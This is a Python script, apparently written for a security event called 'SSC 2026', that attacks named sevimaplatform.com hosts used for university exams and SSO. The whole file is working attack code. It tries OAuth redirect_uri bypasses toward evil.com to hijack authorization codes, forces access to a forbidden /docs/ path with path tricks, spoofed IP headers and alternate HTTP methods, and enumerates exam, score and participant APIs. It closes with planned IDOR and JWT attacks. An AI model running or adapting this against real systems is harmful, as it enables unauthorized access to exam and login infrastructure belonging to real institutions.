"""
SSC 2026 - OAuth Analysis & /docs/ Bypass Attempt
Berdasarkan temuan: CBT menggunakan OAuth dengan client_id yang terekspos
"""
import requests
import json
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

S = requests.Session()
S.verify = False
S.timeout = 12

# Data dari CBT redirect (sudah terekspos publik)
CBT_CLIENT_ID = "73c8faac-1548-43ad-92cb-7690e121fd8e"
CBT_REDIRECT_URI = "https://cbt.ssc.sevimaplatform.com/auth"
SSO_BASE = "https://sso.ssc.sevimaplatform.com"
CBT_BASE = "https://cbt.ssc.sevimaplatform.com"


def test_oauth_misconfigs():
    """Test OAuth misconfiguration pada SSO."""
    print("\n" + "="*65)
    print("  OAUTH FLOW ANALYSIS")
    print(f"  Client ID: {CBT_CLIENT_ID}")
    print("="*65)

    # 1. Endpoint discovery SSO OAuth
    sso_oauth_paths = [
        "/sessions/authorize",
        "/oauth/authorize",
        "/oauth/token",
        "/oauth/clients",
        "/api/oauth/clients",
        "/sessions/token",
        "/.well-known/openid-configuration",
        "/.well-known/oauth-authorization-server",
        "/api/v1/oauth",
        "/oauth/introspect",
    ]

    print("\n  [SSO OAuth Endpoint Discovery]")
    found_endpoints = []
    for path in sso_oauth_paths:
        url = SSO_BASE + path
        try:
            r = S.get(url, allow_redirects=False)
            if r.status_code not in (404,):
                ct = r.headers.get("Content-Type", "")
                print(f"  [{r.status_code}] {path} | {ct[:50]}")
                loc = r.headers.get("Location", "")
                if loc:
                    print(f"           -> {loc[:100]}")
                if r.status_code == 200 and "json" in ct:
                    try:
                        d = r.json()
                        print(f"    JSON: {str(d)[:200]}")
                    except Exception:
                        pass
                found_endpoints.append(path)
        except Exception as e:
            pass

    # 2. Test redirect_uri bypass (Critical OAuth vuln)
    print("\n  [REDIRECT URI BYPASS TEST]")
    print("  Jika redirect_uri bisa diubah ke domain lain = auth code hijacking")

    auth_url_base = f"{SSO_BASE}/sessions/authorize?client_id={CBT_CLIENT_ID}&response_type=code"
    bypass_uris = [
        "https://evil.com",
        "https://cbt.ssc.sevimaplatform.com.evil.com/auth",
        "https://cbt.ssc.sevimaplatform.com/auth/../../../evil",
        CBT_REDIRECT_URI,  # legitimate (baseline)
    ]

    for uri in bypass_uris:
        test_url = f"{auth_url_base}&redirect_uri={uri}"
        try:
            r = S.get(test_url, allow_redirects=False)
            loc = r.headers.get("Location", "")
            if "evil.com" in loc:
                print(f"  [!!!] REDIRECT URI BYPASS! -> {loc}")
            elif r.status_code in (200, 302):
                status_note = "OK (legitimate)" if uri == CBT_REDIRECT_URI else "CHECK RESPONSE"
                print(f"  [{r.status_code}] {uri[:60]} | {status_note} | loc={loc[:80]}")
            else:
                print(f"  [{r.status_code}] {uri[:60]} | Rejected")
        except Exception as e:
            print(f"  [ERROR] {uri[:60]}: {e}")

    # 3. Apakah ada endpoint list clients?
    print("\n  [OAUTH CLIENT ENUMERATION]")
    client_paths = [
        f"/sessions/authorize?client_id={CBT_CLIENT_ID}&response_type=code",
        "/oauth/clients",
        "/api/v1/clients",
        "/api/oauth/clients",
    ]
    for path in client_paths:
        url = SSO_BASE + path
        try:
            r = S.get(url, allow_redirects=False)
            if r.status_code != 404:
                ct = r.headers.get("Content-Type", "")
                print(f"  [{r.status_code}] {path}")
                if "json" in ct:
                    try:
                        d = r.json()
                        print(f"    {str(d)[:300]}")
                    except Exception:
                        pass
        except Exception:
            pass

    return found_endpoints


def test_docs_bypass():
    """
    univ-a/b /docs/ return 403.
    Test berbagai bypass technique.
    """
    print("\n" + "="*65)
    print("  403 BYPASS: /docs/ on univ-a/b")
    print("  Target mungkin punya dokumentasi API tersembunyi!")
    print("="*65)

    base_urls = [
        "https://universitas-a.ssc.sevimaplatform.com",
        "https://universitas-b.ssc.sevimaplatform.com",
    ]

    bypass_attempts = [
        "/docs/",
        "/docs",
        "/Docs/",
        "/DOCS/",
        "/docs/index",
        "/docs/index.html",
        "/docs/api",
        "/docs/v1",
        "/%2Fdocs%2F",
        "/docs;/",
        "//docs//",
        "/docs/..",
        "/docs/../docs/",
    ]

    bypass_headers = [
        {},
        {"X-Original-URL": "/"},
        {"X-Rewrite-URL": "/"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"Referer": "https://universitas-a.ssc.sevimaplatform.com/"},
    ]

    for base in base_urls:
        name = "univ-a" if "universitas-a" in base else "univ-b"
        print(f"\n  Testing {name}:")

        # Path bypass
        for path in bypass_attempts:
            url = base + path
            try:
                r = S.get(url, allow_redirects=False)
                if r.status_code != 403:
                    print(f"  [!] [{r.status_code}] Path bypass: {path}")
                    if r.status_code == 200:
                        print(f"      Content: {r.text[:200]}")
            except Exception:
                pass

        # Header bypass pada /docs/
        url = base + "/docs/"
        for hdrs in bypass_headers:
            if not hdrs:
                continue
            try:
                r = S.get(url, headers=hdrs, allow_redirects=False)
                if r.status_code != 403:
                    print(f"  [!] [{r.status_code}] Header bypass: {hdrs}")
            except Exception:
                pass

        # Coba /docs/ dengan metode berbeda
        for method in ["OPTIONS", "TRACE", "HEAD", "PUT", "PATCH"]:
            try:
                r = S.request(method, base + "/docs/", allow_redirects=False)
                if r.status_code not in (403, 405, 501):
                    print(f"  [!] [{r.status_code}] Method: {method}")
            except Exception:
                pass

        print(f"  (scan selesai untuk {name})")


def test_cbt_auth_bypass():
    """Test apakah /auth endpoint di CBT bisa diakses langsung."""
    print("\n" + "="*65)
    print("  CBT: /auth endpoint Analysis")
    print("="*65)

    cbt_paths = [
        "/auth",
        "/auth?code=test",
        "/auth?code=AAAA&state=test",
        "/api",
        "/api/v1",
        "/api/exam",
        "/api/exams",
        "/api/question",
        "/api/result",
        "/api/score",
        "/api/participant",
        "/api/session",
    ]

    for path in cbt_paths:
        url = CBT_BASE + path
        try:
            r = S.get(url, allow_redirects=False)
            ct = r.headers.get("Content-Type", "")
            if r.status_code not in (404,):
                loc = r.headers.get("Location", "")
                print(f"  [{r.status_code}] {path} | {ct[:40]}")
                if loc:
                    print(f"           -> {loc[:100]}")
                if r.status_code == 200 and "json" in ct:
                    try:
                        d = r.json()
                        print(f"    JSON: {str(d)[:300]}")
                    except Exception:
                        pass
        except Exception as e:
            pass


def main():
    print("\n" + "="*65)
    print("  SSC 2026 - OAuth & 403 Bypass Analysis")
    print("="*65)

    oauth_endpoints = test_oauth_misconfigs()
    test_docs_bypass()
    test_cbt_auth_bypass()

    print("\n" + "="*65)
    print("  NEXT STEPS:")
    print("="*65)
    print("  1. Daftar dan login ke SSO untuk mendapat token")
    print("  2. Test IDOR pada API edlink dengan token")
    print("  3. Analisis JWT token yang didapat")
    print("  4. Submit missing headers sebagai Low findings")
    print("="*65)


if __name__ == "__main__":
    main()
